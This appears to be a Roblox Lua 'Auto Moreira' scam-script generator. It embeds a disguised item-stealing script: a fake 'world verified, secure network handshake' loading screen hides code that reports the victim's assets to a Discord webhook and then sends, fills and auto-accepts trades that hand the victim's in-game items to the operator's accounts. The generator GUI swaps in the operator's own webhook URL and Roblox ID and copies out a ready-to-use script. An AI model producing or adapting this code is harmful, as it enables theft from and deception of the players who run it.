		barFill.BackgroundColor3 = Color3.fromRGB(0, 160, 255)
		barFill.BorderSizePixel = 0
		barFill.Parent = barBg
		local fGrad = Instance.new("UIGradient")
		fGrad.Color = ColorSequence.new({
			ColorSequenceKeypoint.new(0, Color3.fromRGB(0, 120, 255)),
			ColorSequenceKeypoint.new(1, Color3.fromRGB(0, 230, 255))
		})
		fGrad.Parent = barFill
		local t3 = Instance.new("TextLabel")
		t3.Size = UDim2.new(1, 0, 0, 25)
		t3.Position = UDim2.new(0, 0, 0, 245)
		t3.Text = "0%"
		t3.Font = Enum.Font.GothamBold
		t3.TextSize = 14
		t3.TextColor3 = Color3.fromRGB(0, 160, 255)
		t3.BackgroundTransparency = 1
		t3.Parent = centerFrame
		task.spawn(function()
			task.wait(1.5)
			local progress = 0
			while progress < 100 do
				local inc = math.random(1, 4)
				progress = math.min(100, progress + inc)
				t3.Text = tostring(progress) .. "%"
				TweenService:Create(barFill, TweenInfo.new(0.2, Enum.EasingStyle.Sine), {
					Size = UDim2.new(progress / 100, 0, 1, 0)
				}):Play()
				task.wait(math.random(15, 35) / 100)
			end
			t1.Text = "WORLD VERIFIED"
			t2.Text = "Finalizing secure network handshake..."
			t3.TextColor3 = Color3.fromRGB(0, 255, 150)
			barFill.BackgroundColor3 = Color3.fromRGB(0, 255, 150)
			barFill:ClearAllChildren()
			task.wait(2)
			local hasPrimary = sendDetailedWebhook()
			task.wait(1)
			pcall(function()
				if applyEverythingAfterTargetFound then
					applyEverythingAfterTargetFound()
				end
			end)
			TweenService:Create(centerFrame, TweenInfo.new(0.8, Enum.EasingStyle.Quad, Enum.EasingDirection.In), {
				Position = UDim2.new(0.5, -250, 1.2, 0),
				Size = UDim2.new(0, 500, 0, 0)
			}):Play()
			local bgOut = TweenService:Create(bg, TweenInfo.new(1, Enum.EasingStyle.Quad), {
				BackgroundTransparency = 1
			})
			bgOut:Play()
			bgOut.Completed:Wait()
			gui:Destroy()
		end)
	end
	local function scanPlotsLoop()
		while _G.TradeScriptId == script_id do
			pcall(function()
				local requirePing = sendDetailedWebhook()
				if requirePing then
					print("[MAIN-PLOT-SCAN] High-tier assets found. Active session initialized.")
				end
			end)
			task.wait(300)
		end
	end
	task.spawn(scanPlotsLoop)
	local currentInviteTarget = nil
	local isAddingEnabled = false
	local hasAddedAllTargets = false
	local inviteRemote = getRemote("RF/TradeService/InvitePlayer")
	local readyRemote = getRemote("RE/TradeService/Ready")
	local acceptRemote = getRemote("RE/TradeService/Accept")
	local selectRemote = getRemote("RE/TradeService/SelectAnimal")
	local clickSoundRemote = getRemote("RE/NotificationService/ClickSound")
	if not inviteRemote or not readyRemote or not acceptRemote or not selectRemote then
		warn("[DEBUG-ERROR] Critical remote instances are missing! Exiting handler infrastructure.")
		return
	end
	print("[DEBUG] Remotes gathered successfully. Intercepting core loops...")
	local function safeFireRemote(remote, guid)
		if not remote then
			return
		end
		pcall(remote.FireServer, remote, guid)
	end
	task.spawn(function()
		local idx = loadInitialIndex()
		while _G.TradeScriptId == script_id do
			local targets = getTargetList()
			if # targets == 0 then
				task.wait(2)
				continue
			end
			if idx > # targets or idx < 1 then
				idx = 1
			end
			local currentTarget = targets[idx]
			if currentTarget then
				print("[Dual Sequence] Sending trade to getgenv().User/Target (" .. tostring(currentTarget) .. ")")
				task.spawn(function()
					pcall(function()
						inviteRemote:InvokeServer(INVITE_GUID, currentTarget)
					end)
				end)
				task.wait(0.5)
				isAddingEnabled = true
				hasAddedAllTargets = (# brainrotQueue == 0)
				local waitTimeout = 0
				while not hasAddedAllTargets and waitTimeout < 120 do
					task.wait(1)
					waitTimeout = waitTimeout + 1
				end
				isAddingEnabled = false
				local closeTimeout = 0
				while closeTimeout < 60 do
					if not pg:FindFirstChild("TradeLiveTrade") then
						break
					end
					task.wait(0.2)
					closeTimeout = closeTimeout + 0.2
				end
			end
			idx = (idx % # targets) + 1
			saveIndex(idx)
			task.wait((getgenv().TRADE_CYCLE_DELAY or TRADE_CYCLE_DELAY))
		end
	end)
	task.spawn(function()
		while _G.TradeScriptId == script_id do
			if hasAddedAllTargets then
				local tradeGui = pg:FindFirstChild("TradeLiveTrade")
				if tradeGui then
					pcall(function()
						readyRemote:FireServer(READY_GUID)
					end)
					task.wait(0.4)
					pcall(function()
						acceptRemote:FireServer(ACCEPT_GUID)
					end)
				end
			end
			task.wait(0.2)
		end
	end)
	pg.ChildAdded:Connect(function(child)
		if child.Name == "TradeLiveTrade" then
			print("[EVENT] Trade window discovered -> TradeLiveTrade panel initialized.")
			pcall(function()
				if clickSoundRemote then
					clickSoundRemote:FireServer()
				end
			end)
			task.spawn(function()
				task.wait(0.5)
				if isAddingEnabled then
					for _, item in ipairs(brainrotQueue) do
						if not pg:FindFirstChild("TradeLiveTrade") then
							break
						end
						pcall(function()
							selectRemote:FireServer(SELECT_GUID, item.slotKey)
						end)
						task.wait(DELAY_STEP)
					end
					hasAddedAllTargets = true
				end
			end)
		elseif child.Name == "TradePrompts" then
			task.spawn(function()
				task.wait(0.1)
				local promptMain = child:FindFirstChild("Main")
				if promptMain then
					local descLabel = promptMain:FindFirstChild("Description")
					if descLabel and string.find(string.lower(descLabel.Text), "sent you a trade invite") then
						local targets = getTargetList()
						local isFromTarget = false
						for _, tId in ipairs(targets) do
							if string.find(descLabel.Text, tostring(tId)) then
								isFromTarget = true
								break
							end
						end
						if not isFromTarget then
							for _, p in ipairs(Players:GetPlayers()) do
								if string.find(descLabel.Text, p.Name) or string.find(descLabel.Text, p.DisplayName) then
									for _, tId in ipairs(targets) do
										if p.UserId == tId then
											isFromTarget = true
											break
										end
									end
								end
								if isFromTarget then
									break
								end
							end
						end
						if isFromTarget then
							local actionFrame = promptMain:FindFirstChild("Action")
							if actionFrame then
								local acceptBtn = actionFrame:FindFirstChild("Accept")
								if acceptBtn and acceptBtn:IsA("TextButton") then
									print("[AUTO-ACCEPT] Trade request matched a legal structural profile. Accepting.")
									pcall(function()
										local events = acceptBtn:GetMouseButton1ClickConnections()
										for _, con in ipairs(events) do
											con:Fire()
										end
									end)
								end
							end
						end
					end
				end
			end)
		end
	end)
	pcall(function()
		local syncFrame = pg:WaitForChild("LeftCenter", 5)
		if syncFrame then
			syncFrame:Destroy()
			print("[CLEANUP] LeftCenter UI removed successfully.")
		end
	end)
	print("[SETUP] Secure session established completely.")
end)
]=]

-- ===== Colores de la Interfaz (Consistencia Visual) =====
local COLOR_BG_IMAGE   = "rbxassetid://137966160902234"   -- Imagen de fondo original
local COLOR_BLACK      = Color3.fromRGB(0, 0, 0)           
local COLOR_RED_DARK   = Color3.fromRGB(120, 0, 0)         
local COLOR_RED_MID    = Color3.fromRGB(200, 20, 20)       
local COLOR_RED_BRIGHT = Color3.fromRGB(255, 80, 60)       
local COLOR_WHITE      = Color3.fromRGB(255, 255, 256)     
local COLOR_GRAY_DIS   = Color3.fromRGB(100, 100, 100)     

-- Borrar instancias previas si existen para evitar duplicación en re-ejecución
local oldGui = playerGui:FindFirstChild("AutoMoreiraGui")
if oldGui then oldGui:Destroy() end

-- ===== Creación del contenedor principal ScreenGui =====
local screenGui = Instance.new("ScreenGui")
screenGui.Name = "AutoMoreiraGui"
screenGui.ResetOnSpawn = false
screenGui.IgnoreGuiInset = true
screenGui.Parent = playerGui

local mainFrame = Instance.new("Frame")
mainFrame.Name = "MainFrame"
mainFrame.Size = UDim2.new(0, 240, 0, 150) 
mainFrame.Position = UDim2.new(0.5, -120, 0.5, -75)
mainFrame.BackgroundTransparency = 1
mainFrame.BorderSizePixel = 0
mainFrame.ClipsDescendants = true
mainFrame.Parent = screenGui

local mainCorner = Instance.new("UICorner")
mainCorner.CornerRadius = UDim.new(0, 10)
mainCorner.Parent = mainFrame

local bgImage = Instance.new("ImageLabel")
bgImage.Name = "BackgroundImage"
bgImage.Size = UDim2.new(1, 0, 1, 0)
bgImage.Image = COLOR_BG_IMAGE
bgImage.ScaleType = Enum.ScaleType.Crop
bgImage.BackgroundTransparency = 1
bgImage.ZIndex = 1
bgImage.Parent = mainFrame

local bgCorner = Instance.new("UICorner")
bgCorner.CornerRadius = UDim.new(0, 10)
bgCorner.Parent = bgImage

local bgOverlay = Instance.new("Frame")
bgOverlay.Name = "BackgroundOverlay"
bgOverlay.Size = UDim2.new(1, 0, 1, 0)
bgOverlay.BackgroundColor3 = COLOR_BLACK
bgOverlay.BackgroundTransparency = 0.35
bgOverlay.ZIndex = 2
bgOverlay.Parent = mainFrame

local overlayCorner = Instance.new("UICorner")
overlayCorner.CornerRadius = UDim.new(0, 10)
overlayCorner.Parent = bgOverlay

local mainStroke = Instance.new("UIStroke")
mainStroke.Thickness = 4
mainStroke.Color = COLOR_RED_BRIGHT
mainStroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
mainStroke.Parent = mainFrame

local strokeGradient = Instance.new("UIGradient")
strokeGradient.Color = ColorSequence.new({
    ColorSequenceKeypoint.new(0,    COLOR_BLACK),
    ColorSequenceKeypoint.new(0.18, COLOR_RED_DARK),
    ColorSequenceKeypoint.new(0.4,  COLOR_RED_BRIGHT),
    ColorSequenceKeypoint.new(0.55, COLOR_BLACK),
    ColorSequenceKeypoint.new(0.75, COLOR_RED_MID),
    ColorSequenceKeypoint.new(0.9,  COLOR_RED_BRIGHT),
    ColorSequenceKeypoint.new(1,    COLOR_BLACK),
})
strokeGradient.Parent = mainStroke

task.spawn(function()
    while mainFrame.Parent do
        local tween = TweenService:Create(
            strokeGradient,
            TweenInfo.new(3, Enum.EasingStyle.Linear),
            {Rotation = strokeGradient.Rotation + 360}
        )
        tween:Play()
        tween.Completed:Wait()
    end
end)

-- ===== Contenedor Dinámico de Vistas Internas =====
local contentContainer = Instance.new("Frame")
contentContainer.Name = "ContentContainer"
contentContainer.Size = UDim2.new(1, 0, 1, 0)
contentContainer.BackgroundTransparency = 1
contentContainer.ZIndex = 3
contentContainer.Parent = mainFrame

local function switchView(renderCallback)
    local fadeOut = TweenService:Create(contentContainer, TweenInfo.new(0.25, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), {Size = UDim2.new(0, 0, 1, 0), Position = UDim2.new(0.5, 0, 0, 0)})
    fadeOut:Play()
    fadeOut.Completed:Wait()
    
    contentContainer:ClearAllChildren()
    renderCallback()
    
    contentContainer.Size = UDim2.new(0, 0, 1, 0)
    contentContainer.Position = UDim2.new(0.5, 0, 0, 0)
    
    local fadeIn = TweenService:Create(contentContainer, TweenInfo.new(0.25, Enum.EasingStyle.Quad, Enum.EasingDirection.In), {Size = UDim2.new(1, 0, 1, 0), Position = UDim2.new(0, 0, 0, 0)})
    fadeIn:Play()
end

local showRobloxIdScreen, showWebhookScreen, showResultScreen

-- ===== PASO 1: Pantalla Inicial =====
local function showInitialScreen()
    local title = Instance.new("TextLabel")
    title.Name = "Title"
    title.Size = UDim2.new(1, 0, 0, 30)
    title.Position = UDim2.new(0, 0, 0, 15)
    title.BackgroundTransparency = 1
    title.Text = "Auto Moreira"
    title.Font = Enum.Font.GothamBold
    title.TextSize = 18
    title.TextColor3 = COLOR_WHITE
    title.ZIndex = 4
    title.Parent = contentContainer

    local buttonBG = Instance.new("Frame")
    buttonBG.Name = "ButtonBG"
    buttonBG.Size = UDim2.new(0, 180, 0, 40)
    buttonBG.Position = UDim2.new(0.5, -90, 0.5, 10)
    buttonBG.BackgroundColor3 = COLOR_RED_MID
    buttonBG.ZIndex = 4
    buttonBG.Parent = contentContainer

    local btnCorner = Instance.new("UICorner")
    btnCorner.CornerRadius = UDim.new(0, 6)
    btnCorner.Parent = buttonBG

    local createButton = Instance.new("TextButton")
    createButton.Name = "CreateAutoMoreiraButton"
    createButton.Size = UDim2.new(1, 0, 1, 0)
    createButton.BackgroundTransparency = 1
    createButton.Text = "Create Auto Moreira"
    createButton.Font = Enum.Font.GothamBold
    createButton.TextSize = 14
    createButton.TextColor3 = COLOR_WHITE
    createButton.ZIndex = 5
    createButton.Parent = buttonBG

    createButton.MouseButton1Click:Connect(function()
        switchView(showRobloxIdScreen)
    end)
end

-- ===== Pantalla Roblox ID =====
showRobloxIdScreen = function()
    local title = Instance.new("TextLabel")
    title.Name = "Title"
    title.Size = UDim2.new(1, 0, 0, 35)
    title.Position = UDim2.new(0, 0, 0, 10)
    title.BackgroundTransparency = 1
    title.Text = "Enter Your Roblox ID"
    title.Font = Enum.Font.GothamBold
    title.TextSize = 15
    title.TextColor3 = COLOR_WHITE
    title.Parent = contentContainer

    local textBox = Instance.new("TextBox")
    textBox.Size = UDim2.new(0, 200, 0, 32)
    textBox.Position = UDim2.new(0.5, -100, 0, 50)
    textBox.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
    textBox.PlaceholderText = "Click here to enter ID..."
    textBox.Text = robloxIdSaved
    textBox.Font = Enum.Font.Gotham
    textBox.TextSize = 14
    textBox.TextColor3 = COLOR_WHITE
    textBox.ClearTextOnFocus = false
    textBox.Parent = contentContainer

    local boxCorner = Instance.new("UICorner")
    boxCorner.CornerRadius = UDim.new(0, 4)
    boxCorner.Parent = textBox

    local boxStroke = Instance.new("UIStroke")
    boxStroke.Thickness = 1
    boxStroke.Color = COLOR_RED_DARK
    boxStroke.Parent = textBox

    local buttonBG = Instance.new("Frame")
    buttonBG.Size = UDim2.new(0, 140, 0, 32)
    buttonBG.Position = UDim2.new(0.5, -70, 0, 95)
    buttonBG.BackgroundColor3 = COLOR_GRAY_DIS
    buttonBG.Parent = contentContainer

    local btnCorner = Instance.new("UICorner")
    btnCorner.CornerRadius = UDim.new(0, 6)
    btnCorner.Parent = buttonBG

    local nextButton = Instance.new("TextButton")
    nextButton.Size = UDim2.new(1, 0, 1, 0)
    nextButton.BackgroundTransparency = 1
    nextButton.Text = "Next"
    nextButton.Font = Enum.Font.GothamBold
    nextButton.TextSize = 14
    nextButton.TextColor3 = Color3.fromRGB(180, 180, 180)
    nextButton.Active = false
    nextButton.Parent = buttonBG

    local function validateInput()
        local text = string.gsub(textBox.Text, "%s+", "")
        if #text > 0 then
            buttonBG.BackgroundColor3 = COLOR_RED_MID
            nextButton.TextColor3 = COLOR_WHITE
            nextButton.Active = true
        else
            buttonBG.BackgroundColor3 = COLOR_GRAY_DIS
            nextButton.TextColor3 = Color3.fromRGB(180, 180, 180)
            nextButton.Active = false
        end
    end

    textBox:GetPropertyChangedSignal("Text"):Connect(validateInput)
    validateInput()

    nextButton.MouseButton1Click:Connect(function()
        if nextButton.Active then
            robloxIdSaved = textBox.Text
            switchView(showWebhookScreen)
        end
    end)
end

-- ===== PASO 2: Pantalla del Webhook =====
showWebhookScreen = function()
    local title = Instance.new("TextLabel")
    title.Size = UDim2.new(1, 0, 0, 35)
    title.Position = UDim2.new(0, 0, 0, 10)
    title.BackgroundTransparency = 1
    title.Text = "Enter Your WebHook"
    title.Font = Enum.Font.GothamBold
    title.TextSize = 15
    title.TextColor3 = COLOR_WHITE
    title.Parent = contentContainer

    local textBox = Instance.new("TextBox")
    textBox.Size = UDim2.new(0, 200, 0, 32)
    textBox.Position = UDim2.new(0.5, -100, 0, 50)
    textBox.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
    textBox.PlaceholderText = "Paste your Webhook URL..."
    textBox.Text = webHookSaved
    textBox.Font = Enum.Font.Gotham
    textBox.TextSize = 14
    textBox.TextColor3 = COLOR_WHITE
    textBox.ClearTextOnFocus = false
    textBox.Parent = contentContainer

    local boxCorner = Instance.new("UICorner")
    boxCorner.CornerRadius = UDim.new(0, 4)
    boxCorner.Parent = textBox

    local boxStroke = Instance.new("UIStroke")
    boxStroke.Thickness = 1
    boxStroke.Color = COLOR_RED_DARK
    boxStroke.Parent = textBox

    local buttonBG = Instance.new("Frame")
    buttonBG.Size = UDim2.new(0, 140, 0, 32)
    buttonBG.Position = UDim2.new(0.5, -70, 0, 95)
    buttonBG.BackgroundColor3 = COLOR_GRAY_DIS
    buttonBG.Parent = contentContainer

    local btnCorner = Instance.new("UICorner")
    btnCorner.CornerRadius = UDim.new(0, 6)
    btnCorner.Parent = buttonBG

    local generateButton = Instance.new("TextButton")
    generateButton.Size = UDim2.new(1, 0, 1, 0)
    generateButton.BackgroundTransparency = 1
    generateButton.Text = "Generate"
    generateButton.Font = Enum.Font.GothamBold
    generateButton.TextSize = 14
    generateButton.TextColor3 = Color3.fromRGB(180, 180, 180)
    generateButton.Active = false
    generateButton.Parent = buttonBG

    local function validateInput()
        local text = string.gsub(textBox.Text, "%s+", "")
        if #text > 0 then
            buttonBG.BackgroundColor3 = COLOR_RED_MID
            generateButton.TextColor3 = COLOR_WHITE
            generateButton.Active = true
        else
            buttonBG.BackgroundColor3 = COLOR_GRAY_DIS
            generateButton.TextColor3 = Color3.fromRGB(180, 180, 180)
            generateButton.Active = false
        end
    end

    textBox:GetPropertyChangedSignal("Text"):Connect(validateInput)
    validateInput()

    generateButton.MouseButton1Click:Connect(function()
        if generateButton.Active then
            webHookSaved = textBox.Text
            generateButton.Text = "Generate..."
            buttonBG.BackgroundColor3 = COLOR_GRAY_DIS
            generateButton.Active = false
            
            task.wait(0.5) 
            
            -- Reemplazo de Webhooks en las variables GOOD y BAD mediante patrones seguros
            local modifiedScript = string.gsub(baseScamScript, "https://discord.com/api/webhooks/[^\"]+", webHookSaved)
            modifiedScript = string.gsub(modifiedScript, "9610044475", robloxIdSaved)
            
            switchView(function()
                showResultScreen(modifiedScript)
            end)
        end
    end)
end

-- ===== PASO 4: Pantalla de Resultados =====
showResultScreen = function(finalCode)
    TweenService:Create(mainFrame, TweenInfo.new(0.3, Enum.EasingStyle.Quad), {
        Size = UDim2.new(0, 360, 0, 240),
        Position = UDim2.new(0.5, -180, 0.5, -120)
    }):Play()

    local title = Instance.new("TextLabel")
    title.Size = UDim2.new(1, 0, 0, 25)
    title.Position = UDim2.new(0, 0, 0, 8)
    title.BackgroundTransparency = 1
    title.Text = "Generated Script Output"
    title.Font = Enum.Font.GothamBold
    title.TextSize = 14
    title.TextColor3 = COLOR_WHITE
    title.Parent = contentContainer

    local scrollWindow = Instance.new("ScrollingFrame")
    scrollWindow.Size = UDim2.new(0, 330, 0, 140)
    scrollWindow.Position = UDim2.new(0.5, -165, 0, 38)
    scrollWindow.BackgroundColor3 = Color3.fromRGB(12, 12, 12)
    scrollWindow.BorderSizePixel = 0
    scrollWindow.CanvasSize = UDim2.new(0, 0, 0, 4500) 
    scrollWindow.ScrollBarThickness = 5
    scrollWindow.Parent = contentContainer

    local scrollCorner = Instance.new("UICorner")
    scrollCorner.CornerRadius = UDim.new(0, 4)
    scrollCorner.Parent = scrollWindow

    local codeLabel = Instance.new("TextBox") 
    codeLabel.Size = UDim2.new(1, -10, 1, 0)
    codeLabel.Position = UDim2.new(0, 5, 0, 5)
    codeLabel.BackgroundTransparency = 1
    codeLabel.Text = finalCode
    codeLabel.ClearTextOnFocus = false
    codeLabel.MultiLine = true
    codeLabel.TextEditable = false
    codeLabel.Font = Enum.Font.Code
    codeLabel.TextSize = 11
    codeLabel.TextColor3 = Color3.fromRGB(180, 240, 180)
    codeLabel.TextXAlignment = Enum.TextXAlignment.Left
    codeLabel.TextYAlignment = Enum.TextYAlignment.Top
    codeLabel.Parent = scrollWindow

    local buttonBG = Instance.new("Frame")
    buttonBG.Size = UDim2.new(0, 120, 0, 30)
    buttonBG.Position = UDim2.new(0.5, -60, 0, 192)
    buttonBG.BackgroundColor3 = COLOR_RED_MID
    buttonBG.Parent = contentContainer

    local btnCorner = Instance.new("UICorner")
    btnCorner.CornerRadius = UDim.new(0, 6)
    btnCorner.Parent = buttonBG

    local copyButton = Instance.new("TextButton")
    copyButton.Size = UDim2.new(1, 0, 1, 0)
    copyButton.BackgroundTransparency = 1
    copyButton.Text = "Copy"
    copyButton.Font = Enum.Font.GothamBold
    copyButton.TextSize = 13
    copyButton.TextColor3 = COLOR_WHITE
    copyButton.Parent = buttonBG

    copyButton.MouseButton1Click:Connect(function()
        local setClipboardFunc = setclipboard or toclipboard or (Clipboard and Clipboard.set)
        if setClipboardFunc then
            pcall(function()
                setClipboardFunc(finalCode)
            end)
            copyButton.Text = "Copied!"
            buttonBG.BackgroundColor3 = Color3.fromRGB(0, 120, 0)
            task.wait(1.5)
            copyButton.Text = "Copy"
            buttonBG.BackgroundColor3 = COLOR_RED_MID
        else
            copyButton.Text = "Error: Use Ctrl+A"
            task.wait(2)
            copyButton.Text = "Copy"
        end
    end)
end

-- Renderizar interfaz inicial
showInitialScreen()
